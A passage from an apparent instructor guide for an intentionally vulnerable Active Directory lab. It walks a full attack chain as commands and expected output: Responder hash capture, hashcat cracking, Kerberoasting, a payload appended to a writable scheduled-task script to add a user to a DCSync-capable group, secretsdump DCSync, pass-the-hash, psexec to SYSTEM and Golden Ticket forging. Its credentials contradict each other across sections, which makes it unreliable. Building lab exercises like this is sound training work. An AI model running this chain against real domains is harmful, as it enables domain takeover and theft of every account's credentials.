# Case Archive backup operation
$Source = "\\COM-DC01\CaseArchive"
$Destination = "C:\Temp\CaseArchiveBackup"

if (-not (Test-Path $Destination)) {
    New-Item -ItemType Directory -Path $Destination -Force | Out-Null
}

Add-Content -Path $LogPath -Value "$Time BackupSync completed."
```

Permissions:

| Principal | Permission |
|---|---|
| `SYSTEM` | Full Control |
| `Administrators` | Full Control |
| `Users` | Read & Execute only |
| `Authenticated Users` | Read & Execute only or absent |

The intended weakness is:

```text
BackupSync runs as svc_dispatch, but backup.ps1 is writable by local Administrators.
```

Because `svc_briefcase` is local admin on `COM-TEMP01`, it can modify this script.

---

## 23. Create Scheduled Task `BackupSync`

On `COM-TEMP01`, open:

```text
Task Scheduler
```

Select:

```text
Create Task
```

Do not use Create Basic Task.

### General Tab

```text
Name: BackupSync
Description: Synchronizes local briefcase archive metadata with dispatch backup records.
User: TEMPS-COMMISSIO\svc_dispatch
Run whether user is logged on or not: checked
Run with highest privileges: checked
Configure for: Windows 10 / Windows 11
```

### Triggers Tab

Create a daily trigger or any realistic schedule.

Suggested:

```text
Daily at 03:15
Allow task to be run on demand: enabled in Settings tab
```

### Actions Tab

```text
Action: Start a program
Program/script: powershell.exe
Arguments: -NoProfile -ExecutionPolicy Bypass -File "C:\Scripts\backup.ps1"
Start in: C:\Scripts
```

### Conditions Tab

Uncheck anything that may prevent execution:

```text
Start only if computer is on AC power
Start only if network connection is available
```

### Settings Tab

Recommended:

```text
Allow task to be run on demand: checked
Run task as soon as possible after a scheduled start is missed: checked
If the task fails, restart every: 1 minute
Attempt restart up to: 3 times
```

When prompted, enter the `svc_dispatch` password.

---

## 24. Scheduled Task Validation

From `COM-TEMP01`, run:

```powershell
schtasks /run /tn BackupSync
```

Check:

```powershell
type C:\Scripts\backup.log
```

Expected:

```text
BackupSync started.
BackupSync completed.
```

Check task result:

```powershell
schtasks /query /tn BackupSync /v /fo list
```

Expected:

```text
Last Result: 0
```

### Confirm Task Identity

Append or insert:

```powershell
whoami /all > C:\Scripts\whoami-task.txt
```

Run the task, then check:

```powershell
type C:\Scripts\whoami-task.txt
```

Expected:

```text
temps-commissio\svc_dispatch
```

---

## 25. Intended Exploit Payload
```Powershell
Add-Content -Path C:\Scripts\backup.ps1 -Value "`r`nnet group `"Infrastructure Operators`" dot /add /domain"
```

For reliability, you can use ADSI/LDAP modification rather than `net group`.

Payload to add to `backup.ps1` during exploitation:

```powershell
try {
    $group = [ADSI]"LDAP://CN=Infrastructure Operators,OU=Delegated Groups,OU=Groups,OU=Temps Commission,DC=temps-commission,DC=local"
    $user  = [ADSI]"LDAP://CN=dot,OU=Case Management,OU=Users,OU=Temps Commission,DC=temps-commission,DC=local"

    $group.Properties["member"].Add($user.distinguishedName)
    $group.CommitChanges()

    "SUCCESS: dot added to Infrastructure Operators" | Out-File C:\Scripts\adsi-result.txt
}
catch {
    "FAILED" | Out-File C:\Scripts\adsi-result.txt
    $_ | Out-File C:\Scripts\adsi-result.txt -Append
}
```

After running the task:

```powershell
type C:\Scripts\adsi-result.txt
```

Expected:

```text
SUCCESS: dot added to Infrastructure Operators
```

On the DC, verify:

```powershell
Get-ADGroupMember "Infrastructure Operators"
```

Expected:

```text
dot
```

---

# Part VII — Validation from Kali

## 26. Initial Capture and Crack

Start Responder on Kali:

```bash
sudo responder -I <interface>
```

When `COM-FIELD01` triggers the nonexistent UNC path, capture `dot` NetNTLMv2.

Crack with Hashcat:

```bash
hashcat -m 5600 dot-netntlmv2.txt /usr/share/wordlists/rockyou.txt
```

Expected credential:

```text
TEMPS-COMMISSIO\dot:sunshine
```

---

## 27. Validate `dot`

```bash
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38'
nxc smb 10.77.10.30 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38'
nxc smb 10.77.10.20 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38'
```

Expected before final escalation:

```text
Valid credentials
No Pwn3d on DC
No local admin
No WinRM access
```

LDAP enumeration:

```bash
nxc ldap 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38' --users
nxc ldap 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38' --groups
nxc ldap 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38' --computers
```

---

## 28. Kerberoast `svc_briefcase`

Using Impacket:

```bash
impacket-GetUserSPNs temps-commission.local/dot:'//BiteMeSideWays38' -dc-ip 10.77.10.10 -request -outputfile kerberoast.txt
```

Or with NetExec if supported:

```bash
nxc ldap 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38' --kerberoasting kerberoast.txt
```

If the hash begins with:

```text
$krb5tgs$18$
```

use AES256 Kerberoast mode:

```bash
hashcat -m 19700 kerberoast.txt /usr/share/wordlists/rockyou.txt
```

Expected cracked credential:

```text
TEMPS-COMMISSIO\svc_briefcase:`!!HeadHunter&00)`
```

---

## 29. Validate `svc_briefcase` Workstation Access

SMB:

```bash
nxc smb 10.77.10.30 -d TEMPS-COMMISSIO -u svc_briefcase -p '!!HeadHunter&00)'
nxc smb 10.77.10.20 -d TEMPS-COMMISSIO -u svc_briefcase -p '!!HeadHunter&00)'
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u svc_briefcase -p '!!HeadHunter&00)'
```

Expected:

```text
COM-FIELD01: Pwn3d!
COM-TEMP01:  Pwn3d!
COM-DC01:    valid account, no Pwn3d
```

WinRM:

```bash
nxc winrm 10.77.10.30 -d TEMPS-COMMISSIO -u svc_briefcase -p '!!HeadHunter&00)'
nxc winrm 10.77.10.20 -d TEMPS-COMMISSIO -u svc_briefcase -p '!!HeadHunter&00)'
```

Expected:

```text
Pwn3d! on both workstations
```

Evil-WinRM:

```bash
evil-winrm -i 10.77.10.20 -u svc_briefcase -p 'Password1'
```

Inside the session:

```powershell
whoami /all
```

Expected key indicators:

```text
temps-commissio\svc_briefcase
BUILTIN\Administrators
High Mandatory Level
```

---

## 30. Secrets Dumping Behavior on Workstations

Expected local admin artifacts from workstations:

```text
Local SAM hashes
Local Administrator hash, even if account is disabled
LSA secrets
DCC2 / MSCache v2 cached domain logon verifiers
Machine account secret, e.g. COM-FIELD01$
DPAPI-related material/noise
```

Expected protected LSASS behavior:

```text
nxc lsassy / LSASS dumping should be unable to dump LSASS or should not yield reusable domain credentials.
```

Desired result:

```text
Credential Guard / modern protection prevents useful LSASS domain credential theft.
SAM/LSA still produces local and cached artifacts.
DCC2 hashes are not pass-the-hash usable and should not crack to privileged credentials.
```

Important distinction:

```text
COM-TEMP01\herb is a local account.
TEMPS-COMMISSIO\herb is a domain account.
Same visible name does not mean same security principal.
```

---

## 31. Exploit BackupSync

From Evil-WinRM on `COM-TEMP01` as `svc_briefcase`, modify:

```text
C:\Scripts\backup.ps1
```

Add the ADSI payload from section 25.

Trigger the task:

```powershell
schtasks /run /tn BackupSync
```

Check:

```powershell
type C:\Scripts\whoami-task.txt
type C:\Scripts\adsi-result.txt
```

Expected:

```text
temps-commissio\svc_dispatch
SUCCESS: dot added to Infrastructure Operators
```

Then validate that `dot` is now in the DCSync group. On `COM-DC01`:

```powershell
Get-ADGroupMember "Infrastructure Operators"
```

Expected:

```text
dot
```

From Kali, SMB authentication to the DC may still show valid credentials without `Pwn3d!` because `dot` is not a local administrator on the DC in the DCSync design:

```bash
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38'
```

Expected:

```text
Valid credentials, but no Pwn3d required
```

---

## 32. DCSync Domain Credentials

After `dot` is added to `Infrastructure Operators`, the account receives DCSync capability through group membership. This is the final privilege bridge in the current lab design.

The account does **not** need to be local administrator on `COM-DC01`.

### 32.1 Prove DCSync Was Not Available Before Exploitation

Before running the BackupSync payload, test from Kali:

```bash
impacket-secretsdump 'TEMPS-COMMISSIO/dot://BiteMeSideWays38@10.77.10.10' -just-dc-user krbtgt
```

Expected before exploitation:

```text
ERROR_DS_DRA_ACCESS_DENIED
replication access was denied
```

### 32.2 Prove DCSync Works After Exploitation

After BackupSync adds `dot` to `Infrastructure Operators`, run a targeted DCSync test first:

```bash
impacket-secretsdump 'TEMPS-COMMISSIO/dot://BiteMeSideWays38@10.77.10.10' -just-dc-user krbtgt
```

Expected successful proof:

```text
krbtgt:502:<LM_HASH>:<NTLM_HASH>:::
```

Then perform the broader domain dump:

```bash
impacket-secretsdump 'TEMPS-COMMISSIO/dot://BiteMeSideWays38@10.77.10.10' -just-dc -outputfile temps-dcsync
```

Expected output includes domain credential material such as:

```text
Administrator:500:<LM>:<NTLM>:::
krbtgt:502:<LM>:<NTLM>:::
dot:<RID>:<LM>:<NTLM>:::
aj.carmichael:<RID>:<LM>:<NTLM>:::
svc_briefcase:<RID>:<LM>:<NTLM>:::
svc_dispatch:<RID>:<LM>:<NTLM>:::
```

If the dump succeeds, the final privilege escalation path is complete.

### 32.3 Validate `aj.carmichael` Domain Admin Hash

Because `aj.carmichael` is a Domain Admin / high-value privileged user, the NTLM hash from DCSync can be validated with pass-the-hash.

From Kali:

```bash
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u aj.carmichael -H '<AJ_CARMICHAEL_NTLM_HASH>'
```

Expected:

```text
Pwn3d!
```

Optional workstation validation:

```bash
nxc smb 10.77.10.20 -d TEMPS-COMMISSIO -u aj.carmichael -H '<AJ_CARMICHAEL_NTLM_HASH>'
nxc smb 10.77.10.30 -d TEMPS-COMMISSIO -u aj.carmichael -H '<AJ_CARMICHAEL_NTLM_HASH>'
```

Expected:

```text
Pwn3d!
```

Optional Impacket execution proof:

```bash
impacket-psexec -hashes :<AJ_CARMICHAEL_NTLM_HASH> 'TEMPS-COMMISSIO/aj.carmichael@10.77.10.10'
```

Expected inside the shell:

```cmd
whoami
hostname
```

Expected result:

```text
nt authority\system
COM-DC01
```

### 32.4 Validate Built-in Domain Administrator Hash

If DCSync outputs:

```text
Administrator:500:<LM>:<NTLM>:::
```

that is the domain built-in Administrator account on a domain controller, not a normal workstation-style local SAM account.

Test it with domain authentication:

```bash
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u Administrator -H '<ADMINISTRATOR_NTLM_HASH>'
```

Expected:

```text
Pwn3d!
```

Do not use `--local-auth` against the DC for this account.

## 33. Optional Golden Ticket Proof

Modern Windows Server 2025 behavior may reject older RC4/NTLM-style Golden Tickets. Prefer AES.

Required values:

| Item | Source |
|---|---|
| Domain SID | `impacket-lookupsid` or BloodHound/AD |
| `krbtgt` AES256 key | `secretsdump` Kerberos key output |
| Existing enabled user RID | `dot` RID from NTDS dump or AD |
| Domain FQDN | `temps-commission.local` |
| DC hostname | `COM-DC01.temps-commission.local` |

Create Golden Ticket for existing user `dot`:

```bash
impacket-ticketer \
  -aesKey <KRBTGT_AES256_KEY> \
  -domain-sid <DOMAIN_SID_WITHOUT_RID> \
  -domain temps-commission.local \
  -user-id <DOT_RID> \
  -groups 512,513,518,519,520 \
  dot
```

Use it:

```bash
export KRB5CCNAME=$(pwd)/dot.ccache
impacket-psexec -k -no-pass temps-commission.local/dot@COM-DC01.temps-commission.local
```

Expected proof with `psexec`:

```text
nt authority\system
COM-DC01
```

Notes:

```text
KDC_ERR_ETYPE_NOSUPP usually indicates RC4/NTLM ticket type is rejected.
KDC_ERR_TGT_REVOKED may occur when forging tickets for nonexistent users or mismatched RID/SID.
STATUS_MORE_PROCESSING_REQUIRED usually means Kerberos/authentication negotiation still needs correction.
```

---

# Part VIII — BloodHound

## 34. BloodHound Collection

Collect with ACLs included so BloodHound can see both the delegated group-control edge and the DCSync rights.

The expected path after the DCSync redesign is:

```text
svc_dispatch
-- GenericAll -->
Infrastructure Operators
-- GetChanges / GetChangesAll / GetChangesInFilteredSet -->
TEMPS-COMMISSION.LOCAL
```

Depending on the BloodHound version, the DCSync rights may appear as separate edges:

```text
GetChanges
GetChangesAll
GetChangesInFilteredSet
```

The expected final path is **not**:

```text
Infrastructure Operators -- MemberOf --> Commission Admins
Commission Admins -- AdminTo --> COM-DC01
```

That old path was intentionally removed because it caused AdminSDHolder/SDProp instability.

---

### Option A — Collect from a Domain Machine with SharpHound CE

From a domain-joined Windows machine, run SharpHound CE:

```powershell
.\SharpHound.exe -c All -d temps-commission.local --zipfilename temps-commission-bh.zip
```

If you want to focus specifically on ACL/object-control data:

```powershell
.\SharpHound.exe -c ACL,ObjectProps,Group -d temps-commission.local --zipfilename temps-commission-acl.zip
```

Import the resulting ZIP file into BloodHound CE.

---

### Option B — Collect from Kali with NetExec

From Kali, collect BloodHound data with NetExec:

```bash
nxc ldap 10.77.10.10 \
  -d TEMPS-COMMISSIO \
  -u dot \
  -p '//BiteMeSideWays38' \
  --bloodhound \
  --collection All \
  --dns-server 10.77.10.10
```

If your NetExec version supports explicit collection methods, ACL-focused collection can also be tested:

```bash
nxc ldap 10.77.10.10 \
  -d TEMPS-COMMISSIO \
  -u dot \
  -p '//BiteMeSideWays38' \
  --bloodhound \
  --collection ACL,ObjectProps,Group \
  --dns-server 10.77.10.10
```

Import the generated BloodHound ZIP or JSON output into BloodHound CE.

---

### Option C — Collect from Kali with `bloodhound-ce-python`

Install or update the collector:

```bash
pipx install bloodhound-ce
```

or, if already installed:

```bash
pipx upgrade bloodhound-ce
```

Add the DC to `/etc/hosts` if needed:

```text
10.77.10.10    COM-DC01 COM-DC01.temps-commission.local temps-commission.local
```

Run a full collection:

```bash
bloodhound-ce-python \
  -d temps-commission.local \
  -u dot \
  -p '//BiteMeSideWays38' \
  -ns 10.77.10.10 \
  -dc COM-DC01.temps-commission.local \
  -c All \
  --zip
```

If you want an ACL-focused collection:

```bash
bloodhound-ce-python \
  -d temps-commission.local \
  -u dot \
  -p '//BiteMeSideWays38' \
  -ns 10.77.10.10 \
  -dc COM-DC01.temps-commission.local \
  -c ACL,ObjectProps,Group \
  --zip
```

If LDAPS is required or preferred, use the DC FQDN and LDAPS options supported by your installed version. Check available flags with:

```bash
bloodhound-ce-python --help
```

Then import the generated ZIP into BloodHound CE.

---

### Expected BloodHound Result

After importing fresh collection data, inspect:

```text
svc_dispatch > Outbound Object Control
Infrastructure Operators > Inbound Object Control
TEMPS-COMMISSION.LOCAL domain object > Inbound Control / DCSync rights
```

Expected edges:

```text
svc_dispatch -- GenericAll --> Infrastructure Operators
Infrastructure Operators -- GetChanges --> TEMPS-COMMISSION.LOCAL
Infrastructure Operators -- GetChangesAll --> TEMPS-COMMISSION.LOCAL
Infrastructure Operators -- GetChangesInFilteredSet --> TEMPS-COMMISSION.LOCAL
```

The graph should show that `svc_dispatch` can control the group that has replication rights over the domain.

---

### Troubleshooting Collection Visibility

If the direct object-control edge does not appear, check both the source and target nodes:

```text
svc_dispatch > Outbound Object Control
Infrastructure Operators > Inbound Object Control
```

If the DCSync rights do not appear, check the domain object:

```text
TEMPS-COMMISSION.LOCAL > Inbound Control
```

Also verify that the collection actually contains ACL data by extracting the ZIP and searching the JSON:

```bash
grep -Rni "svc_dispatch\|Infrastructure Operators\|GenericAll\|GetChanges\|Replicating Directory" .
```

If you see the objects but not the ACL edges, recollect with an explicit ACL-focused method:

```powershell
.\SharpHound.exe -c ACL,ObjectProps,Group -d temps-commission.local --zipfilename temps-commission-acl.zip
```

or:

```bash
bloodhound-ce-python \
  -d temps-commission.local \
  -u dot \
  -p '//BiteMeSideWays38' \
  -ns 10.77.10.10 \
  -dc COM-DC01.temps-commission.local \
  -c ACL,ObjectProps,Group \
  --zip
```

If BloodHound still shows stale data, clear the database or use a fresh BloodHound CE workspace before importing the new ZIP.

---

# Part IX — Final State

## 35. User-to-Machine Access Matrix

| Identity | `COM-DC01` | `COM-TEMP01` | `COM-FIELD01` |
|---|---|---|---|
| `TEMPS-COMMISSIO\Administrator` | Domain Admin | Admin access | Admin access |
| `TEMPS-COMMISSIO\dot` | Regular user before exploit; DCSync-capable after added to Infrastructure Operators; not necessarily local admin on DC | Valid domain user, no local admin | Foothold user profile, no local admin |
| `TEMPS-COMMISSIO\svc_briefcase` | Valid domain account, no DC admin | Local Administrator, WinRM works | Local Administrator, WinRM works |
| `TEMPS-COMMISSIO\svc_dispatch` | Can modify Infrastructure Operators only through delegated ACE; no interactive/DC admin access | Scheduled task identity for BackupSync | No intended access |
| `TEMPS-COMMISSIO\Infrastructure Operators` | Has DCSync rights over the domain root | No local admin role required | No local admin role required |
| `TEMPS-COMMISSIO\herb` | Domain user, separate from local `herb` | Domain user only unless otherwise granted | Domain user only |
| `COM-TEMP01\herb` | N/A | Local Administrator noise account | N/A |
| `TEMPS-COMMISSIO\aj.carmichael` | Domain Admin / pass-the-hash validation target after DCSync | Admin access if privileged group applies | Admin access if privileged group applies |

Important final-state distinction:

```text
dot becomes DCSync-capable, not necessarily DC local administrator.
aj.carmichael hash validates final compromise with Pwn3d / command execution.
```

## 36. Intended Lab Weaknesses

The environment intentionally contains:

- LLMNR/NBT-NS/WebDAV-style name-resolution capture opportunity.
- Weak initial domain user password for `dot`.
- Kerberoastable service account `svc_briefcase` with weak password.
- `svc_briefcase` as local admin on both workstations.
- WinRM enabled on workstations.
- `COM-FIELD01` as a realistic but mostly dead-end host.
- Local account naming ambiguity: `COM-TEMP01\herb` vs `TEMPS-COMMISSIO\herb`.
- Local admin secrets dumping noise: SAM, LSA, DCC2, machine account material.
- LSASS dumping blocked or unproductive due to modern protections.
- Scheduled task `BackupSync` running as `svc_dispatch`.
- `backup.ps1` writable by local Administrators.
- `svc_dispatch` delegated Full Control / GenericAll over `Infrastructure Operators`.
- `Infrastructure Operators` granted DCSync rights over the domain root.
- `Infrastructure Operators` intentionally **not** nested into `Commission Admins` or other protected admin groups.
- Final domain credential extraction possible through DCSync after the intended chain is completed.
- `aj.carmichael` Domain Admin hash validates final compromise through pass-the-hash.

These weaknesses are intentional and must remain confined to the isolated lab.

---

# Part X — Validation Checklist

## 37. Network and DNS

From each Windows host:

```cmd
ping 10.77.10.10
nslookup COM-DC01.temps-commission.local
nslookup temps-commission.local
```

From Kali:

```bash
ping -c 1 COM-DC01.temps-commission.local
nmap -Pn -p 445,5985 10.77.10.20
nmap -Pn -p 445,5985 10.77.10.30
```

Expected:

```text
DC resolves and answers DNS.
Workstation SMB 445 reachable.
Workstation WinRM 5985 reachable after configuration.
```

---

## 38. Domain Trust

On each workstation:

```cmd
systeminfo | findstr /B /C:"Domain"
whoami
```

Expected domain:

```text
temps-commission.local
```

If a workstation says the trust relationship failed, leave and rejoin the domain, then place the computer object back into the correct OU.

---

## 39. Local Group Membership

On `COM-FIELD01`:

```cmd
net localgroup Administrators
```

Expected:

```text
TEMPS-COMMISSIO\svc_briefcase
TEMPS-COMMISSIO\Domain Admins
```

On `COM-TEMP01`:

```cmd
net localgroup Administrators
```

Expected:

```text
TEMPS-COMMISSIO\svc_briefcase
TEMPS-COMMISSIO\Domain Admins
COM-TEMP01\herb, if configured
```

---

## 40. Kerberoasting

```bash
impacket-GetUserSPNs temps-commission.local/dot:sunshine -dc-ip 10.77.10.10 -request
```

Expected:

```text
svc_briefcase appears
svc_dispatch does not appear
```

---

## 41. WinRM Authorization

```bash
nxc winrm 10.77.10.20 -d TEMPS-COMMISSIO -u dot -p '//BiteMeSideWays38'
nxc winrm 10.77.10.20 -d TEMPS-COMMISSIO -u svc_briefcase -p '//BiteMeSideWays38'
```

Expected:

```text
dot: denied / no Pwn3d
svc_briefcase: Pwn3d
```

---

## 42. Scheduled Task

On `COM-TEMP01`:

```powershell
schtasks /query /tn BackupSync /v /fo list
schtasks /run /tn BackupSync
```

Expected:

```text
Task exists.
Task runs as TEMPS-COMMISSIO\svc_dispatch.
Last Result: 0.
```

---

## 43. Delegation and DCSync Rights

On `COM-DC01`, verify in GUI:

```text
Infrastructure Operators
> Properties
> Security
> Advanced
```

Expected delegated control:

```text
TEMPS-COMMISSIO\svc_dispatch
Allow
Full Control
Applies to: This object only
Inherited from: None
```

Verify protection state:

```text
Infrastructure Operators adminCount: empty / not set
Infrastructure Operators Member Of: not Commission Admins, not Domain Admins, not Builtin Administrators
```

Then verify DCSync rights on the domain root:

```text
temps-commission.local
> Properties
> Security
> Advanced
> Infrastructure Operators
```

Expected rights:

```text
Replicating Directory Changes: Allow
Replicating Directory Changes All: Allow
Replicating Directory Changes In Filtered Set: Allow
Applies to: This object only
```

## 44. Final Domain Compromise

After successful scheduled-task abuse, confirm `dot` is in `Infrastructure Operators`:

```powershell
Get-ADGroupMember "Infrastructure Operators"
```

Expected:

```text
dot
```

Confirm DCSync works from Kali:

```bash
impacket-secretsdump 'TEMPS-COMMISSIO/dot://BiteMeSideWays38@10.77.10.10' -just-dc-user krbtgt
```

Expected:

```text
krbtgt hash/keys are dumped
```

Then dump domain credential material:

```bash
impacket-secretsdump 'TEMPS-COMMISSIO/dot://BiteMeSideWays38@10.77.10.10' -just-dc -outputfile temps-dcsync
```

Validate a privileged hash, for example `aj.carmichael`:

```bash
nxc smb 10.77.10.10 -d TEMPS-COMMISSIO -u aj.carmichael -H '<AJ_CARMICHAEL_NTLM_HASH>'
```

Expected:

```text
Pwn3d!
```

That is the clean final proof for the DCSync version of the lab.

# Part XI — Reset and Snapshot Recommendations

## 45. Reset After Successful Test

On `COM-DC01`, remove `dot` from `Infrastructure Operators`:

```powershell
Remove-ADGroupMember -Identity "Infrastructure Operators" -Members dot -Confirm:$false
```

Or use GUI:

```text
ADUC > Infrastructure Operators > Properties > Members > remove dot
```

Do **not** remove the intended lab misconfigurations:

```text
svc_dispatch Full Control over Infrastructure Operators
Infrastructure Operators DCSync rights over the domain root
Infrastructure Operators not nested into Commission Admins or protected admin groups
```

On `COM-TEMP01`, restore clean `backup.ps1` without the ADSI payload.

Remove temporary evidence files if desired:

```text
C:\Scripts\whoami-task.txt
C:\Scripts\adsi-result.txt
C:\Scripts\netgroup-result.txt
```

Optional BloodHound reset:

```text
Clear old database data before importing a fresh final collection.
```

## 46. Snapshot Milestones

Create VirtualBox snapshots at these milestones:

1. Clean OS installation for each VM.
2. `COM-DC01` promoted and DNS working.
3. OU/users/groups created.
4. CaseArchive share and DNS aliases configured.
5. Workstations joined and placed into correct OUs.
6. `dot` foothold trigger configured on `COM-FIELD01`.
7. `svc_briefcase` Kerberoast path configured.
8. `svc_briefcase` local admin and WinRM working on workstations.
9. `BackupSync` and `svc_dispatch` configured.
10. Delegation fixed and validated.
11. Final clean ready state before exploitation.

Suggested final snapshot names:

```text
COM-DC01_TEMPS_READY
COM-TEMP01_BACKUPSYNC_READY
COM-FIELD01_FOOTHOLD_READY
KALI_TEMPS_TOOLING_READY
```

Overall lab-ready snapshot set:

```text
temps-commission-ad-lab-ready
```

---

# Part XII — Student-Facing Attack Summary

A student should be able to complete the lab with this high-level flow:

```text
1. Start with Kali only.
2. Capture dot NetNTLMv2 using Responder.
3. Crack dot:sunshine.
4. Enumerate domain users/groups/computers.
5. Discover and Kerberoast svc_briefcase.
6. Crack svc_briefcase:Password1.
7. Use svc_briefcase to WinRM into FIELD01 and TEMP01.
8. Learn that FIELD01 contains mostly local-noise artifacts.
9. Enumerate TEMP01.
10. Discover BackupSync scheduled task and writable backup.ps1.
11. Modify backup.ps1 to add dot to Infrastructure Operators.
12. Trigger BackupSync.
13. Confirm the task runs as svc_dispatch.
14. Confirm dot is now a member of Infrastructure Operators.
15. Use dot to perform DCSync against the domain root.
16. Validate the aj.carmichael Domain Admin NTLM hash with pass-the-hash.
17. Optionally test Golden Ticket using krbtgt AES key.
```
